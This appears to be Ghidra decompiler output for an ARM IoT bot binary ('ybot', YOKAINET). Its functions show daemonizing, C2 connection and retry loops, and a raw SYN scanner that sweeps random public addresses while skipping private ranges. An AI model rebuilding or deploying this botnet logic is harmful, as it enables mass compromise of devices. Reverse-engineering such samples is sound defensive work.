/*
 * Decompilato con Ghidra 11.4.3
 * Programma: ybot_arm.bin
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione: 114 funzioni nell'intervallo 0x10000-0x21000 (codice applicativo; libc statica esclusa).

// ---- FUN_00010158 @ 00010158 ----

void FUN_00010158(void)

{
  FUN_0001131c();
  return;
}

// ---- FUN_00010170 @ 00010170 ----

void FUN_00010170(void)

{
  int *piVar1;
  code *pcVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 extraout_r1;
  undefined4 *puVar5;
  undefined1 *puVar6;
  undefined1 *extraout_r1_00;
  undefined4 extraout_r1_01;
  undefined1 *extraout_r1_02;
  int *piVar7;
  int *extraout_r2;
  int *extraout_r2_00;
  int iVar8;
  int iVar9;
  bool bVar10;
  undefined4 local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_c;
  
  iVar3 = thunk_EXT_FUN_ffff0fe0();
  piVar7 = (int *)(DAT_000103d4 + 0x10198);
  local_c = **(undefined4 **)(DAT_000103cc + 0x10188 + DAT_000103d0);
  iVar3 = iVar3 + -0x500;
  if (*(int *)(DAT_000103d4 + 0x101a0) != iVar3) {
    uVar4 = 1;
    do {
      iVar8 = *piVar7;
      bVar10 = true;
      if (iVar8 != 0) goto LAB_000101dc;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1;
      piVar7 = extraout_r2;
    } while (!bVar10);
    iVar8 = 0;
LAB_000101dc:
    if (iVar8 != 0) {
      FUN_00029c58(piVar7);
    }
    *(int *)(DAT_000103d8 + 0x10200) = iVar3;
  }
  iVar8 = DAT_000103dc;
  piVar7 = (int *)(DAT_000103dc + 0x10210);
  puVar5 = (undefined4 *)(*(int *)(DAT_000103dc + 0x10208) + 1);
  *(undefined4 **)(DAT_000103dc + 0x10208) = puVar5;
  if (*piVar7 == 0) {
    *(undefined4 *)(iVar8 + 0x10210) = 1;
    local_98 = 0x20;
    local_94 = 0;
    software_interrupt(0);
    puVar5 = &local_98;
  }
  iVar8 = DAT_000103e0;
  piVar7 = (int *)(DAT_000103e0 + 0x10248);
  if (*(int *)(DAT_000103e0 + 0x10254) == 1) {
    piVar1 = (int *)(DAT_000103e0 + 0x1024c);
    *(undefined4 *)(DAT_000103e0 + 0x10254) = 0;
    iVar9 = *piVar1 + -1;
    *(int *)(iVar8 + 0x1024c) = iVar9;
    if (iVar9 == 0) {
      *(undefined4 *)(iVar8 + 0x10250) = 0;
      puVar5 = (undefined4 *)*piVar7;
      do {
        puVar6 = (undefined1 *)puVar5;
        puVar5 = (undefined4 *)FUN_000765a0(piVar7,puVar6,0);
      } while (puVar5 != (undefined4 *)puVar6);
      if (1 < (int)puVar6) {
        FUN_00029d54(DAT_000103e4 + 0x102a4);
        puVar5 = (undefined4 *)extraout_r1_00;
      }
    }
    FUN_0002185c(6,puVar5);
    piVar7 = (int *)(DAT_000103e8 + 0x102b8);
    if (*(int *)(DAT_000103e8 + 0x102c0) != iVar3) {
      uVar4 = 1;
      do {
        iVar8 = *piVar7;
        bVar10 = true;
        if (iVar8 != 0) goto LAB_000102ec;
        (*(code *)&SUB_ffff0fc0)(0,uVar4);
        uVar4 = extraout_r1_01;
        piVar7 = extraout_r2_00;
      } while (!bVar10);
      iVar8 = 0;
LAB_000102ec:
      if (iVar8 != 0) {
        FUN_00029c58(piVar7);
      }
      *(int *)(DAT_000103ec + 0x10310) = iVar3;
    }
    *(int *)(DAT_000103f0 + 0x10318) = *(int *)(DAT_000103f0 + 0x10318) + 1;
  }
  else if (*(int *)(DAT_000103e0 + 0x10254) != 2) goto LAB_0001036c;
  *(undefined4 *)(DAT_000103f4 + 0x1034c) = 3;
  uVar4 = FUN_00031a70(&local_98,0,0x8c);
  local_90 = 0xffffffff;
  local_94 = 0xffffffff;
  FUN_0002189c(6,uVar4,0);
  puVar5 = (undefined4 *)extraout_r1_02;
LAB_0001036c:
  if (*(int *)(DAT_000103f8 + 0x10384) == 3) {
    *(undefined4 *)(DAT_000103f8 + 0x10384) = 4;
    FUN_0002185c(6,puVar5);
  }
  if (*(int *)(DAT_000103fc + 0x103a8) == 4) {
    *(undefined4 *)(DAT_000103fc + 0x103a8) = 5;
    pcVar2 = (code *)software_udf(0,0x103ac);
    (*pcVar2)();
  }
  if (*(int *)(DAT_000103fc + 0x103a8) == 5) {
    *(undefined4 *)(DAT_000103fc + 0x103a8) = 6;
    FUN_00033844(0x7f);
  }
  pcVar2 = (code *)software_udf(0,0x103c8);
  (*pcVar2)();
}

// ---- FUN_00010400 @ 00010400 ----

void FUN_00010400(void)

{
  FUN_00010170();
}

// ---- FUN_00010410 @ 00010410 ----
undefined4 FUN_00010410(int param_1,undefined4 *param_2,undefined4 param_3)

{
  undefined1 uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  int extraout_r1;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  uint local_644;
  int local_638;
  undefined4 local_628;
  uint local_624;
  int local_620;
  uint local_61c;
  undefined4 local_618;
  undefined4 local_614;
  undefined4 local_610;
  undefined4 uStack_60c;
  undefined4 local_604;
  int local_600;
  undefined1 auStack_5fc [16];
  undefined1 auStack_5ec [128];
  undefined4 local_56c;
  undefined4 local_568;
  undefined4 local_564;
  undefined4 local_560;
  uint local_4ec [32];
  undefined1 auStack_46c [8];
  undefined1 auStack_464 [24];
  undefined1 auStack_44c [32];
  undefined1 auStack_42c [8];
  undefined1 auStack_424 [1016];
  int local_2c;
  
  local_628 = 0;
  local_2c = *DAT_000112d0;
  FUN_00021a9c(auStack_5ec,param_2,param_3,0);
  FUN_00021ae0(auStack_5ec,2);
  FUN_00021a4c(0,auStack_5ec,0);
  FUN_00021748(0x11,1);
  FUN_00021748(5,&LAB_0001b5ec);
  FUN_00021748(0xd,1);
  FUN_0001fcb0(auStack_44c,0x20);
  if ((param_1 == 2) && (iVar2 = FUN_0001fbbc(param_2[1]), iVar2 < 0x20)) {
    FUN_0001fc40(auStack_44c,param_2[1]);
    uVar9 = param_2[1];
    uVar8 = FUN_0001fbbc(uVar9);
    FUN_0001fcb0(uVar9,uVar8);
  }
  FUN_0001b9fc(auStack_44c);
  uVar8 = *param_2;
  iVar2 = FUN_00031ba8(uVar8,s__var_tmp__ybotd_00096568);
  if (iVar2 != 0) {
    FUN_0003607c(uVar8);
  }
  DAT_0009a6e8 = FUN_0001ffa0();
  DAT_0009a760 = 0x11b820d9;
  DAT_0009a75c = 0x17000002;
  FUN_0001d8e0();
  DAT_00096434 = FUN_0001b6f4;
  FUN_0001c384();
  uVar3 = FUN_0001c3dc();
  FUN_0001c558(auStack_46c,(uVar3 & 7) + 8);
  uVar9 = *param_2;
  iVar2 = 0;
  auStack_464[uVar3 & 7] = 0;
  uVar8 = FUN_0001fbbc(uVar9);
  FUN_0001fcb0(uVar9,uVar8);
  FUN_0001fc40(*param_2,auStack_46c);
  FUN_0001fcb0(auStack_46c,0x20);
  uVar3 = FUN_0001c3dc();
  FUN_0001c558(auStack_46c,(uVar3 & 7) + 8);
  auStack_464[uVar3 & 7] = 0;
  FUN_00037804(0xf,auStack_46c);
  thunk_FUN_0001d850(1);
  uVar8 = FUN_0001e5b0(1,&local_628);
  FUN_000360c0(1,uVar8,local_628);
  FUN_000360c0(1,"\n");
  thunk_FUN_0001d850(1);
  local_618 = 0;
  local_61c = 1;
LAB_00010628:
  while (DAT_0009666c = FUN_00038790(2,1,0), DAT_0009666c == 0xffffffff) {
LAB_00010ad8:
    FUN_0003482c(1);
  }
  FUN_000385e0(DAT_0009666c,1,2,&local_61c,4);
  uVar3 = DAT_0009666c;
  uVar4 = FUN_000353dc(DAT_0009666c,3,0);
  FUN_000353dc(uVar3,4,uVar4 | 0x800);
  local_560 = 0;
  local_564 = 0;
  local_56c._0_2_ = 2;
  if (DAT_00096430 != '\0') {
    local_568 = 0x100007f;
    local_56c._2_2_ = 0xd1a3;
    piVar5 = (int *)FUN_0002165c();
    *piVar5 = 0;
    iVar6 = FUN_00037f80(DAT_0009666c,&local_56c,0x10);
    if (iVar6 == 0) goto LAB_000106ec;
    if (*piVar5 != 99) goto LAB_000109f8;
    DAT_00096430 = '\0';
    FUN_00035324(DAT_0009666c);
    DAT_0009666c = 0xffffffff;
    goto LAB_00010628;
  }
  local_568 = DAT_0009a6e8;
  local_56c._2_2_ = 0xd1a3;
  piVar5 = (int *)FUN_0002165c();
  *piVar5 = 0;
  iVar6 = FUN_00037f80(DAT_0009666c,&local_56c,0x10);
  if (iVar6 != 0) {
LAB_000109f8:
    thunk_FUN_0001d850(2);
    uVar8 = FUN_0001e5b0(2,&local_618);
    FUN_000360c0(1,uVar8,local_618);
    FUN_000360c0(1,"\n");
    thunk_FUN_0001d850(2);
    local_4ec[1] = 0x100007f;
    local_4ec[0] = 0xd1a30002;
    local_4ec[3] = 0;
    local_4ec[2] = 0;
    iVar6 = FUN_00037fa0(DAT_0009666c,local_4ec,0x10);
    if (iVar6 == -1) {
      local_4ec[1] = DAT_0009a6e8;
      FUN_00037fa0(DAT_0009666c,local_4ec,0x10);
    }
    iVar2 = iVar2 + 1;
    FUN_00035324(DAT_0009666c);
    DAT_0009666c = 0xffffffff;
    if (0xf < iVar2) {
      FUN_0001a258(0xd1a3);
    }
    FUN_000376a8(300000);
    goto LAB_00010628;
  }
LAB_000106ec:
  iVar6 = FUN_00038250(DAT_0009666c,1);
  if (iVar6 == -1) {
    FUN_00035324(DAT_0009666c);
    DAT_0009666c = 0xffffffff;
    goto LAB_00010ad8;
  }
  iVar2 = FUN_00022274("YOKAINET_NO_DAEMON");
  if (iVar2 == 0) {
    iVar2 = FUN_00033878();
    if (0 < iVar2) {
LAB_00010974:
      if (local_2c != *DAT_000112d0) {
        FUN_00038940();
      }
      return 0;
    }
    FUN_00034810();
  }
  FUN_00021748(0x11,0);
  FUN_00021748(10,&LAB_0001b5d8);
  FUN_00021748(0xf,&LAB_0001b5d8);
  FUN_00021748(1);
  FUN_00021748(2,1);
  FUN_00021748(3,1);
  uVar8 = FUN_00033e10();
  uVar8 = FUN_000388ac(auStack_42c,0x20,2,0x20,&DAT_0007a4e0,uVar8);
  iVar2 = FUN_00035cac(s__var_tmp__ybotd_pid_0009643c,0x241,0x1a4);
  if (-1 < iVar2) {
    FUN_0001b69c(iVar2,auStack_42c,uVar8);
    FUN_00035324(iVar2);
  }
joined_r0x000107c0:
  if (DAT_000976dc == 0) {
    do {
      iVar2 = FUN_00035e18(&local_604);
      uVar8 = local_604;
      if (iVar2 == -1) {
LAB_000107d8:
        FUN_0003482c(1);
      }
      else {
        uVar3 = FUN_000353dc(local_604,3,0);
        FUN_000353dc(uVar8,4,uVar3 | 0x800);
        iVar2 = FUN_00033878();
        if (iVar2 == 0) {
          FUN_00035324(local_604);
          DAT_00096438 = local_600;
          uVar3 = FUN_000353dc(local_600,3,0);
          FUN_000353dc(local_600,4,uVar3 | 0x800);
          FUN_000347f0(0,0);
          uVar3 = FUN_0001c3dc();
          FUN_0001c558(auStack_42c,(uVar3 & 7) + 8);
          auStack_424[uVar3 & 7] = 0;
          FUN_00037804(0xf,auStack_42c,0,0,0);
          FUN_00035324(0);
          FUN_00035324(1);
          FUN_00035324(2);
          uVar10 = FUN_000330ec(0);
          FUN_0001b634();
          FUN_000347f0(0,0);
          iVar6 = FUN_00033e10();
          FUN_000129fc();
          FUN_0001c118();
          FUN_0001b1dc();
          FUN_0001c7cc();
          FUN_00016f3c();
          FUN_00016370();
          FUN_000156c0();
          FUN_0001155c();
          FUN_00018fb8();
          FUN_000184b8();
          FUN_000201fc();
          FUN_00017a34();
          FUN_0001f214();
          FUN_00011fd4();
          FUN_0001e710();
          FUN_00021748(0xf,0);
          FUN_00021748(0xd,1);
          FUN_00021748(1);
          FUN_00021748(2,1);
          FUN_00021748(3,1);
          FUN_00021748(0x11,1);
          FUN_0001a838();
          FUN_0001a194();
          goto LAB_00010cf8;
        }
        FUN_00035324(local_600);
        DAT_00096438 = -1;
        if (iVar2 < 1) {
          FUN_00035324(local_604);
          goto LAB_000107d8;
        }
        uVar10 = FUN_000330ec(0);
        local_61c = 0;
        do {
          iVar6 = FUN_00035294(iVar2,&local_61c,1);
          if ((iVar2 == iVar6) || ((iVar6 == -1 && (*piVar5 != 4)))) goto LAB_0001090c;
          local_614 = 1;
          local_618 = local_604;
          iVar6 = FUN_00035e64(&local_618,1,1000);
          if (0 < iVar6) {
            do {
              iVar6 = FUN_00035f2c(local_604,auStack_42c,0x40);
            } while (0 < iVar6);
            uVar10 = FUN_000330ec(0);
          }
          if (DAT_000976dc != 0) goto LAB_0001090c;
          uVar11 = FUN_000330ec();
        } while ((int)((int)((ulonglong)uVar11 >> 0x20) -
                      ((int)((ulonglong)uVar10 >> 0x20) + (uint)((uint)uVar11 < (uint)uVar10))) <
                 (int)(uint)((uint)uVar11 - (uint)uVar10 < 0x1f));
        FUN_00021a80(-iVar2,9);
        FUN_00021a80(iVar2,9);
LAB_0001090c:
        if (DAT_000976dc != 0) {
          FUN_00021a80(-iVar2,9);
          FUN_00021a80(iVar2,9);
        }
        do {
          iVar6 = FUN_00035294(iVar2,&local_61c,0);
          if (iVar6 != -1) break;
        } while (*piVar5 == 4);
        FUN_00035324(local_604);
        if (DAT_000976dc == 0) goto code_r0x00010954;
      }
      if (DAT_000976dc != 0) break;
    } while( true );
  }
  goto LAB_00010974;
LAB_00010cf8:
  do {
    local_638 = (int)((ulonglong)uVar10 >> 0x20);
    local_644 = (uint)uVar10;
    FUN_00031a70(&local_56c,0,0x80);
    FUN_00031a70(local_4ec,0,0x80);
    if (DAT_0009666c != 0xffffffff) {
      iVar7 = FUN_000387b0();
      (&local_56c)[iVar7] = (&local_56c)[iVar7] | 1 << (DAT_0009666c & 0x1f);
    }
    if (DAT_00096668 == 0xffffffff) {
      uVar3 = FUN_00038790(2,1,0);
      DAT_00096668 = uVar3;
      if (uVar3 != 0xffffffff) {
        uVar4 = FUN_000353dc(uVar3,3,0);
        FUN_000353dc(uVar3,4,uVar4 | 0x800);
        local_624 = 1;
        FUN_000385e0(DAT_00096668,1,9,&local_624,4);
        local_618 = 3;
        local_620 = 0x1e;
        local_61c = 10;
        FUN_000385e0(DAT_00096668,6,4,&local_620,4);
        FUN_000385e0(DAT_00096668,6,5,&local_61c,4);
        FUN_000385e0(DAT_00096668,6,6,&local_618,4);
        if (DAT_00096434 != (code *)0x0) {
          (*DAT_00096434)();
        }
        DAT_000976d8 = '\x01';
        FUN_00037fa0(DAT_00096668,&DAT_0009a75c,0x10);
        if (DAT_00096668 != 0xffffffff) goto LAB_00010d58;
      }
      FUN_0001b634();
      FUN_000376a8(
                  "/dev/null 2>&1 & break; fi\n  done\n}\ncase \"$1\" in\n stop) do_stop ;;\n restart) do_stop; sleep 1; do_start ;;\n start|\"\") do_start ;;\n *) exit 0 ;;\nesac\nexit 0\n"
                  );
      goto LAB_00010cf8;
    }
LAB_00010d58:
    if (DAT_000976d8 == '\0') {
      iVar7 = FUN_000387b0(DAT_00096668);
      (&local_56c)[iVar7] = (&local_56c)[iVar7] | 1 << (DAT_00096668 & 0x1f);
    }
    else {
      iVar7 = FUN_000387b0(DAT_00096668);
      local_4ec[iVar7] = local_4ec[iVar7] | 1 << (DAT_00096668 & 0x1f);
    }
    local_610 = 0;
    uStack_60c = 0;
    local_618 = 10;
    local_614 = 0;
    uVar3 = DAT_0009666c;
    if ((int)DAT_0009666c < (int)DAT_00096668) {
      uVar3 = DAT_00096668;
    }
    iVar7 = FUN_00037220(uVar3 + 1,&local_56c,local_4ec,0,&local_618);
    if (-1 < DAT_00096438) {
      local_61c = CONCAT31(local_61c._1_3_,0x2e);
      FUN_000360c0(DAT_00096438,&local_61c,1);
    }
    FUN_0001a1d4();
  } while (iVar7 == -1);
  if (iVar7 == 0) {
    local_61c = local_61c & 0xffff0000;
    if (((DAT_00096668 == 0xffffffff) || (DAT_000976d8 != '\0')) ||
       (((iVar7 = FUN_00038424(DAT_00096668,&local_61c,2,0x4000), iVar7 != -1 ||
         (*piVar5 == 4 || *piVar5 == 0xb)) &&
        (uVar11 = FUN_000330ec(0),
        (int)((int)((ulonglong)uVar11 >> 0x20) - (local_638 + (uint)((uint)uVar11 < local_644))) <
        (int)(uint)((uint)uVar11 - local_644 < 0x24))))) goto LAB_00010e30;
    FUN_0001b604();
  }
  else {
LAB_00010e30:
    if ((DAT_0009666c != 0xffffffff) &&
       (iVar7 = FUN_000387b0(), ((&local_56c)[iVar7] & 1 << (DAT_0009666c & 0x1f)) != 0)) {
      local_61c = 0x10;
      FUN_00037ea8(DAT_0009666c,auStack_5fc,&local_61c);
      FUN_0001b3cc();
      FUN_0001a878();
      iVar7 = FUN_00033e30();
      if (1 < iVar7) {
        uVar8 = FUN_00033e30();
        FUN_00021a80(uVar8,10);
      }
      FUN_00021a80(-iVar6,9);
      if (DAT_000976e0 != 0) {
        FUN_00021a80(DAT_000976e0,9);
      }
      FUN_00022258(0);
LAB_00011278:
      FUN_00035324(DAT_00096668);
      DAT_00096668 = 0xffffffff;
      goto LAB_00010cf8;
    }
    if (DAT_000976d8 == '\0') {
      if ((DAT_00096668 != 0xffffffff) &&
         (iVar7 = FUN_000387b0(), ((&local_56c)[iVar7] & 1 << (DAT_00096668 & 0x1f)) != 0)) {
        *piVar5 = 0;
        local_61c = local_61c & 0xffff0000;
        iVar7 = FUN_0003826c(DAT_00096668,&local_61c,2,0x4002);
        if (iVar7 == -1) {
LAB_0001128c:
          if (*piVar5 == 4 || *piVar5 == 0xb) goto LAB_00010cf8;
        }
        else if (iVar7 != 0) {
          if ((local_61c & 0xffff) == 0) {
            iVar7 = FUN_0003826c(DAT_00096668,&local_61c,2,0x4000);
            if (0 < iVar7) goto LAB_00011098;
            goto LAB_00010cf8;
          }
          uVar3 = (local_61c & 0xff) << 8 | local_61c >> 8 & 0xff;
          local_61c = CONCAT22(local_61c._2_2_,(short)uVar3);
          if (0x400 < uVar3) goto LAB_00011278;
          *piVar5 = 0;
          iVar7 = FUN_0003826c(DAT_00096668,auStack_42c,uVar3,0x4002);
          if (iVar7 == -1) goto LAB_0001128c;
          if (iVar7 != 0) {
            FUN_0003826c(DAT_00096668,&local_61c,2,0x4000);
            uVar3 = (local_61c & 0xff) << 8 | local_61c >> 8 & 0xff;
            local_61c = CONCAT22(local_61c._2_2_,(short)uVar3);
            FUN_00038890(DAT_00096668,auStack_42c,uVar3,0x400,0x4000);
            uVar10 = FUN_000330ec(0);
            if ((local_61c & 0xffff) != 0) {
              FUN_00012b90(auStack_42c);
            }
            goto LAB_00010cf8;
          }
        }
        FUN_0001b604();
      }
      goto LAB_00010cf8;
    }
    DAT_000976d8 = '\0';
    iVar7 = FUN_000387b0();
    if ((local_4ec[iVar7] & 1 << (DAT_00096668 & 0x1f)) == 0) {
      if (DAT_00096668 != 0xffffffff) {
        FUN_00035324();
      }
      DAT_00096668 = 0xffffffff;
      FUN_0003482c(1);
      goto LAB_00010cf8;
    }
    local_61c = 4;
    local_620 = iVar2;
    FUN_00038090(DAT_00096668,1,4,&local_620,&local_61c);
    if (local_620 != 0) {
      FUN_00035324(DAT_00096668);
      DAT_00096668 = 0xffffffff;
      uVar8 = FUN_0001c3dc();
      FUN_00020ea0(uVar8,10);
      FUN_0003482c(extraout_r1 + 1);
      goto LAB_00010cf8;
    }
    uVar1 = FUN_0001fbbc(auStack_44c);
    local_624 = CONCAT31(local_624._1_3_,uVar1);
    DAT_0009a6e8 = FUN_0001ffa0();
    FUN_00038424(DAT_00096668,DAT_000112d4,4,0x4000);
    FUN_00038424(DAT_00096668,&local_624,1,0x4000);
    if ((local_624 & 0xff) != 0) {
      FUN_00038424(DAT_00096668,auStack_44c,local_624 & 0xff,0x4000);
    }
  }
LAB_00011098:
  uVar10 = FUN_000330ec(0);
  goto LAB_00010cf8;
code_r0x00010954:
  FUN_00021a80(-iVar2,9);
  FUN_0003482c(1);
  goto joined_r0x000107c0;
}

// ---- entry @ 000112d8 ----

void processEntry entry(undefined4 param_1,undefined4 param_2)

{
  FUN_00020fac(*(undefined4 *)((int)&DAT_00011314 + DAT_00011318 + DAT_00011314),param_2,
               &stack0x00000004,0,0,param_1);
  FUN_00010170();
}

// ---- FUN_0001131c @ 0001131c ----
void FUN_0001131c(void)

{
  if (*(int *)(DAT_00011338 + 0x1132c + DAT_0001133c) == 0) {
    return;
  }
  halt_baddata();
}

// ---- FUN_00011340 @ 00011340 ----

void FUN_00011340(void)

{
  if (DAT_00011364 == DAT_00011360) {
    return;
  }
  if (DAT_00011368 == (code *)0x0) {
    return;
  }
  (*DAT_00011368)();
  return;
}

// ---- FUN_000113a4 @ 000113a4 ----

undefined4 FUN_000113a4(undefined4 param_1)

{
  char *pcVar1;
  undefined4 uVar2;
  
  pcVar1 = DAT_000113dc;
  if (*DAT_000113dc != '\0') {
    return param_1;
  }
  uVar2 = FUN_00011340();
  if (DAT_000113e0 != 0) {
    uVar2 = DAT_000113e4;
  }
  *pcVar1 = '\x01';
  return uVar2;
}

// ---- FUN_000113e8 @ 000113e8 ----

void FUN_000113e8(void)

{
  if ((DAT_0001139c - DAT_00011398 >> 2) - (DAT_0001139c - DAT_00011398 >> 0x1f) >> 1 == 0) {
    return;
  }
  if (DAT_000113a0 == (code *)0x0) {
    return;
  }
  (*DAT_000113a0)();
  return;
}

// ---- FUN_0001141c @ 0001141c ----

void FUN_0001141c(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00011520;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_0009750c;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00011520) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00011524 @ 00011524 ----

void FUN_00011524(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_0001155c @ 0001155c ----
void FUN_0001155c(undefined4 param_1,undefined4 param_2)

{
  uint uVar1;
  undefined2 uVar2;
  undefined4 *puVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  int iVar10;
  undefined4 uVar11;
  uint uVar12;
  undefined4 uVar13;
  int unaff_r8;
  uint *puVar14;
  undefined1 *unaff_r11;
  uint uVar15;
  uint local_740;
  int local_73c;
  int local_734;
  uint local_730 [38];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_00011e8c;
  local_734 = 0;
  DAT_0009753c = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_0009753c || DAT_0009753c == -1) {
    if (local_2c != *DAT_00011e8c) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_0009750c = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x80,0x1520);
  puVar8 = DAT_0009a6e0 + 0x2a400;
  puVar9 = DAT_0009a6e0;
  do {
    puVar9[2] = 0;
    puVar3 = puVar9 + 0x548;
    *puVar9 = 0xffffffff;
    puVar9 = puVar3;
  } while (puVar8 != puVar3);
  local_734 = 0x80;
  uVar4 = FUN_00038790(2,3,6);
  DAT_00097538 = uVar4;
  if (uVar4 != 0xffffffff) {
    uVar5 = FUN_000353dc(uVar4,3,0);
    FUN_000353dc(uVar4,4,uVar5 | 0x800);
    local_734 = 1;
    iVar6 = FUN_000385e0(DAT_00097538,0,3,&local_734,4);
    if (iVar6 == 0) {
      do {
        uVar5 = FUN_0001c3dc();
        local_740 = uVar5 & 0xffff;
      } while (((uVar5 & 0xff) << 8 | uVar5 >> 8 & 0xff) < 0x400);
      unaff_r11 = &DAT_00097510;
      uVar4 = 0x18409;
      DAT_00097510 = 0x45;
      DAT_00097512 = 0x2800;
      DAT_00097514 = FUN_0001c3dc();
      DAT_00097524 = (undefined2)uVar5;
      DAT_00097530 = DAT_00097530 & 0xf | 0x50;
      DAT_00097518 = 0x640;
      DAT_00097526 = 0xb315;
      DAT_00097532 = FUN_0001c3dc();
      DAT_00097531 = DAT_00097531 | 2;
      goto LAB_00011740;
    }
    FUN_00035324(DAT_00097538);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar2 = FUN_0001c3dc();
      iVar6 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r11 + 4) = uVar2;
      *(int *)(unaff_r11 + 0xc) = iVar6;
      do {
        do {
          while( true ) {
            uVar5 = FUN_0001c3dc();
            FUN_000330ec(0);
            FUN_00022320();
            uVar12 = uVar5 & 0xff;
            if (0x10 < uVar12) break;
            if ((uVar4 >> uVar12 & 1) == 0) {
              uVar15 = (uVar5 << 0x10) >> 0x18;
LAB_00011b04:
              if (uVar15 < 0x40 || uVar12 != 100) {
                if (uVar12 != 0xa9 || uVar15 != 0xff) {
                  if (uVar15 < 0x12 || uVar12 != 0xc6) {
                    if (uVar12 < 0xe0) {
                      if (uVar12 < 0x38) {
                        if (uVar12 < 0x1a) {
                          if (0x10 < uVar12 - 6) goto LAB_00011b28;
                          uVar12 = 0x6008c0 >> uVar12;
                        }
                        else {
                          uVar12 = 0x2000009d >> (uVar12 - 0x1a & 0xff);
                        }
                        if ((uVar12 & 1) == 0) goto LAB_00011b28;
                      }
                      else if (1 < (uVar12 + 0x2a & 0xff)) goto LAB_00011b28;
                    }
                  }
                  else if (0x13 < uVar15) goto LAB_00011b28;
                }
              }
              else if (0x7e < uVar15) goto LAB_00011b28;
            }
          }
        } while (((uVar12 == 0x38) || (uVar12 == 0x7f)) ||
                (uVar15 = (uVar5 << 0x10) >> 0x18, uVar12 == 0xc0 && uVar15 == 0xa8));
        if (uVar15 < 0x10 || uVar12 != 0xac) goto LAB_00011b04;
      } while (uVar15 < 0x20);
LAB_00011b28:
      *(uint *)(unaff_r11 + 0x10) = uVar5;
      *(undefined2 *)(unaff_r11 + 10) = 0;
      uVar2 = FUN_00012e74(unaff_r11,0x14);
      iVar6 = DAT_00011e90;
      *(undefined2 *)(unaff_r11 + 10) = uVar2;
      *(undefined4 *)(unaff_r11 + 0x18) = *(undefined4 *)(unaff_r11 + 0x10);
      *(undefined2 *)(unaff_r11 + 0x16) = 0xb315;
      *(undefined2 *)(unaff_r11 + 0x24) = 0;
      uVar2 = FUN_00012ed4(iVar6 + -0x14,iVar6,0x1400,0x14);
      *(undefined2 *)(unaff_r11 + 0x24) = uVar2;
      local_694 = *(undefined4 *)(unaff_r11 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r11 + 0x16),2);
      FUN_000384fc(DAT_00097538,unaff_r11,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_73c = unaff_r8;
    } while (local_734 < 0xa0);
    do {
      iVar6 = 0;
      piVar7 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar7 = 0;
          uVar5 = FUN_00038344(DAT_00097538,auStack_618,0x5ea,0x4000,0,0);
          puVar9 = DAT_0009a6e0;
          if (((int)uVar5 < 1) || (*piVar7 == 0xb)) goto LAB_00011874;
        } while ((((uVar5 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != -0x4ceb)) ||
                ((((local_602 != local_740 || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar5 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar5 * 0x1000000 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 |
                 uVar5 >> 0x18)))));
        if (0x7f < iVar6) break;
        puVar8 = DAT_0009a6e0 + iVar6 * 0x548;
        while (puVar8[2] != 0) {
          iVar6 = iVar6 + 1;
          puVar8 = puVar8 + 0x548;
          if (iVar6 == 0x80) goto LAB_00011874;
        }
        puVar8[3] = local_60c;
        *(undefined2 *)(puVar8 + 4) = 0xb315;
        FUN_0001141c();
      }
LAB_00011874:
      FUN_00031a70(local_730 + 6,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar5 = 0;
